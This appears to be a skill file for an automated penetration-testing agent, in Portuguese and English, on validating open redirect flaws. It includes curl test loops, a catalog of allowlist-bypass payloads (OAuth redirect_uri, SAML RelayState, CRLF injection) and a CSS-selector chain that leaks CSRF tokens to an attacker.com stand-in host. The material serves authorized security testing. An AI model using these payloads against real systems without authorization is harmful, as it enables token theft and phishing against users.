---
skill_id: skill.family.open_redirect
name: Open Redirect
version: 1.1.0
category: vulnerability_testing
family_id: open_redirect
phase_ids:
- P12
- P13
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-redirect
optional_tools:
- katana
- interactsh-client
fallback_tools:
- katana
- interactsh-client
evidence_required:
- request_response_pair
- validation_signal
- oob_callback
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.open_redirect
aliases:
- open redirect
- url= bypass
- allowlist bypass
- redirect parameter
- saml relaystate
- unvalidated redirect
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica open_redirect (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Open Redirect — Redirecionamento 30x para domínio externo controlado.

Família canônica `open_redirect` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.open_redirect`.

# When To Use

- Fase(s) primária(s): P13
- Fases relacionadas: P12, P13
- Gatilhos/aliases: open redirect, url= bypass, allowlist bypass, redirect parameter, saml relaystate, unvalidated redirect

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-redirect`

# Execution Strategy

1. bypass de allowlist: //host, /\host, host.com@allowlisted, unicode lookalike

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-redirect | templates open redirect | stage 1 |

# Payload Candidates

- `?next=https://example.com`
- `?url=//example.com`
- `?return=/%5cexample.com`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: Location 30x apontando para host externo
- weak: parâmetro refletido em link sem redirect server-side

Política de evidência: open_redirect: exigir 30x real ou Location controlado

# Validation Logic

- **Sinal de confirmação**: Redirecionamento 30x para domínio externo controlado.
- **Método seguro**: Confirmar redirect para host externo arbitrário.
- **Ferramentas de confirmação**: `nuclei-redirect`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.open_redirect": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "open_redirect"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.open_redirect) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.open_redirect — Open Redirect Risk Validation

> Fonte: `skills/vulnerability_testing/open_redirect.md` (superseded_by skill.family.open_redirect)

### Objective

Validate whether redirect parameters allow external destinations and whether that creates meaningful trust-boundary or authentication-flow risk. Open redirect severity is determined by context: a redirect in an OAuth/SSO/password-reset flow is critical; a standalone marketing redirect is informational.

### When To Use

Use when parameters such as `next`, `return`, `return_url`, `redirect`, `url`, `continue`, `destination`, `redirect_to`, `back`, `checkout_url`, `failed`, `RelayState` (SAML), or OAuth `redirect_uri` appear in discovered endpoints or reports.

### Preconditions

- Redirect endpoint is in scope.
- External canary domain is approved for validation.
- No phishing, credential capture or user targeting is performed.

### Offensive Reasoning

- O que essa descoberta pode permitir? User redirection to an untrusted destination.
- Isso pode gerar pivo? Yes, when chained with OAuth, SSO, password reset or trusted-domain abuse.
- Isso pode expor credenciais? Only through prohibited phishing; platform records risk without harvesting.
- Isso pode aumentar superficie? Yes, identifies trust-boundary gaps in navigation and auth flows.
- Isso pode virar attack path? Yes, open redirect can support OAuth auth code leakage, token theft, or SSRF bypass.

Common HackerOne open redirect patterns (TOPOPENREDIRECT):
- **Double-slash bypass**: `redirect=//evil.com` — browser interprets as protocol-relative URL.
- **Path traversal**: `redirect=https://target.com/../../evil.com` or `redirect=//..//evil.com`.
- **Backslash bypass**: `redirect=https://evil.com\@target.com` — some parsers treat `\` as `/`.
- **Unicode/Punycode**: `redirect=https://evil。com` (Japanese period) or IDN homograph.
- **@-symbol abuse**: `redirect=https://target.com@evil.com` — user:pass@host format, browser goes to evil.com.
- **POST-based redirect**: Less validated than GET; `Location` header set from POST body param.
- **OAuth `redirect_uri` bypass**: `redirect_uri=https://evil.com%2F@target.com` bypasses allowlist.
- **SAML `RelayState`**: Unvalidated `RelayState` in SAML response → post-auth redirect to attacker.
- **Whitelist bypass via subdomain**: `redirect=https://trusted.target.com.evil.com` passes naive suffix check.

### Execution Strategy

**HOW to identify redirect parameters:**
```bash
### Discover redirect-like parameters
ffuf -u "https://target.com/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  | grep -i "redirect\|return\|next\|continue\|url\|back"

### Check common redirect parameter names in GET requests
for param in "next" "return" "redirect" "url" "continue" "destination" "return_url" \
             "redirect_to" "back" "goto" "target" "redir" "r" "u"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/login?$param=https://example.org/canary1337")
  location=$(curl -sI "https://target.com/login?$param=https://example.org/canary1337" \
    | grep -i "^location:")
  echo "$param: HTTP $status | $location"
done
```

**HOW to test each bypass technique:**
```bash
CANARY="https://example.org"

### Test 1: Direct
curl -sI "https://target.com/redirect?url=$CANARY" | grep -i "^location:"

### Test 2: Double-slash
curl -sI "https://target.com/redirect?url=//example.org" | grep -i "^location:"

### Test 3: Backslash
curl -sI "https://target.com/redirect?url=https://example.org%5c@target.com" | grep -i "^location:"

### Test 4: @ symbol abuse
curl -sI "https://target.com/redirect?url=https://target.com@example.org" | grep -i "^location:"

### Test 5: URL encoding
curl -sI "https://target.com/redirect?url=https:%2f%2fexample.org" | grep -i "^location:"

### Test 6: Path traversal
curl -sI "https://target.com/redirect?url=https://target.com/../../example.org" | grep -i "^location:"

### Test 7: Whitelist bypass (subdomain confusion)
curl -sI "https://target.com/redirect?url=https://target.com.example.org" | grep -i "^location:"

### Test 8: Fragment identifier (some apps strip fragment)
curl -sI "https://target.com/redirect?url=https://target.com%23.example.org" | grep -i "^location:"
```

**HOW to test OAuth `redirect_uri` bypass:**
```bash
### Capture the legitimate OAuth flow
LEGIT_URI="https://target.com/oauth/callback"

### Test bypass variants
for uri_variant in \
  "https://target.com.evil.com/callback" \
  "https://target.com@evil.com/callback" \
  "https://target.com%2F.evil.com/callback" \
  "https://evil.com%2F@target.com/callback"; do
  
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://auth.target.com/oauth/authorize?client_id=TEST&redirect_uri=${uri_variant}&response_type=code")
  echo "redirect_uri=$uri_variant → HTTP $status"
done
```

**HOW to test SAML RelayState:**
```bash
### If SAML flow is present, test RelayState parameter
curl -sI "https://target.com/saml/acs" \
  -X POST \
  -d "SAMLResponse=VALID_ENCODED_RESPONSE&RelayState=https://example.org/canary1337" \
  | grep -i "^location:"
### If redirects to example.org: SAML RelayState open redirect
```

**Negative control: confirmed blocked destination**
```bash
### Test with a clearly blocked domain to verify the allowlist works at all
curl -sI "https://target.com/redirect?url=https://definitely-blocked-domain-12345.com" \
  | grep -i "^location:"
### Should NOT redirect to the blocked domain
```

### Tool Mapping

- curl: capture redirect response and `Location` header.
- ffuf: controlled parameter discovery for redirect-like names.
- curl-headers: header-only confirmation.
- manual_http_probe: fallback for OAuth or SSO flows requiring browser context.

### Payload Candidates

Priority canary domain: use `example.org` (IANA reserved, safe for tests) or an attacker-controlled canary.

```
https://example.org/redirect-canary
//example.org/redirect-canary
https://example.org%2F
https://target.com@example.org
https://target.com.example.org
https://example.org\@target.com
https:%2f%2fexample.org
https://example.org%23.target.com
%0d%0aLocation:%20https://example.org
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP with redirects disabled (`--max-redirs 0`). Expected evidence must include request, status code, `Location` header and control comparison.

### Expected Evidence

For each redirect test:

- `parameter_name`: which parameter was tested (`next`, `return_url`, etc.).
- `bypass_technique`: which bypass was used (direct, double-slash, @-symbol, encoding).
- `redirect_request`: exact curl command with the bypass payload.
- `location_header`: server response `Location` header showing where it redirects.
- `context_classification`: is this redirect in an OAuth flow, SSO, password reset, or standalone?
- `allowed_baseline_redirect`: an allowed (in-scope) destination to confirm the redirect parameter works.
- `negative_control`: a blocked domain test confirming the allowlist does reject some destinations.

**HOW to confirm open redirect:**
- `Location` header in response points to the canary/external domain.
- HTTP status: 301, 302, 303, 307, or 308 with external Location.
- For client-side redirects: `window.location` or `meta refresh` pointing to the external URL.

**HOW to assess severity:**
- **Critical**: Redirect is in OAuth `redirect_uri` → auth code leakage; SAML RelayState; password reset link.
- **High**: Redirect after login (`next` param) — attacker can capture session via token in URL.
- **Medium**: Redirect in checkout or trusted workflow.
- **Low/Informational**: Standalone marketing or navigation redirect with no auth flow involvement.

### Validation Logic

**HOW to validate — step by step:**

1. **Confirm baseline**: Allowed in-scope destination redirects correctly (HTTP 30x + Location to in-scope URL).
2. **Test bypass**: External canary URL returns 30x + Location to external domain.
3. **Confirm it's the server (not client)**: Location header is server-set in HTTP response, not a client-side script.
4. **Classify context**: Is this endpoint part of an auth flow?
5. **Test negative control**: Confirm a completely different domain is blocked.

Status decisions:
- `validated`: Server-side 30x redirect to external domain confirmed in Location header AND context is auth-flow relevant (OAuth, SSO, login redirect, password reset). External redirect confirmed via bypass.
- `partial`: External redirect confirmed but context is standalone/marketing (low severity), OR bypass only works client-side.
- `inconclusive`: All bypass techniques return same in-scope destination or blocked (allowlist enforced).
- `blocked`: OAuth testing requires real client credentials; SSO requires SAML integration.

### Retry Strategy

Try encoding, scheme-relative URL, nested URL and case normalization. Stop if blocked by allowlist and record partial evidence.

Attempt sequence:
1. Direct (`https://example.org`)
2. Double-slash (`//example.org`)
3. URL encoding (`https:%2f%2fexample.org`)
4. @-symbol (`https://target.com@example.org`)
5. Backslash (`https://example.org\@target.com`)
6. Unicode variant (Punycode, full-width characters)

#### reddelexc Techniques (2.1.0)

##### Ideographic Full Stop Bypass (Twitter $X — viral technique)
The Unicode Ideographic Full Stop (。U+3002) can visually appear as a period in hostnames:
```
### Twitter validated that 'evil。com' did NOT end with '.com'
### But the redirect followed 'evil.com' (browsers normalize 。→ .)
https://target.com/redirect?url=https://attacker。com/steal
```
Test by URL-encoding: `%E3%80%82` for the Ideographic Full Stop.

##### CSS Injection via Open Redirect → Data Exfiltration Chain
```
1. Open redirect on target.com/redirect?url=...
2. Target page loads CSS from an external URL parameter
3. Combine: CSS injection via open redirect → CSS attribute selectors leak CSRF tokens
   div[data-token^="a"] { background: url(https://attacker.com/token?c=a) }
```

##### `/..//` Path Traversal in Redirect Parameter
```bash
curl -v 'https://target.com/redirect?url=https://target.com/..//evil.com'
### Or with percent-encoding:
curl -v 'https://target.com/redirect?url=https%3A%2F%2Ftarget.com%2F..%2F%2Fevil.com'
```
Some validators check the prefix but don't normalize path traversal sequences.

##### SAML RelayState Open Redirect
After successful SAML login, the `RelayState` parameter controls where the user is redirected:
```bash
### In SAML AuthnRequest, set RelayState to external URL
POST /saml/consume
SAMLResponse=...&RelayState=https%3A%2F%2Fattacker.com
```
Many SAML implementations don't validate RelayState — it's treated as opaque state.

### Chaining Opportunities

- Open redirect + OAuth → auth code/token leakage to attacker.
- Open redirect + password reset → attacker captures reset link.
- Open redirect + SSRF → bypass SSRF IP allowlist via redirect following.
- Open redirect + XSS → `javascript:` protocol redirect to XSS.
- Open redirect + phishing → trusted-domain link redirects to attacker site.

### False Positive Controls

- Confirm server-side `Location` header (not client-side `window.location`).
- Compare allowed and disallowed domains.
- Do not count browser auto-completion or local client behavior as server issue.
- Confirm the redirect leads to the external domain, not just reflects it in an error message.

### Post-Execution Updates

Update memory with redirect parameters, canary destinations, blocking behavior and attack path candidates.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: Ideographic Full Stop bypass, CSS injection via redirect chain, path traversal in redirect parameter, SAML RelayState from reddelexc TOPOPENREDIRECT.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Double-slash, backslash, @-symbol, encoding bypasses, OAuth redirect_uri bypass, SAML RelayState, whitelist subdomain confusion from TOPOPENREDIRECT.
- Added: parameterized curl test loop, bypass technique catalog with commands, OAuth/SAML specific tests, severity classification by context.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
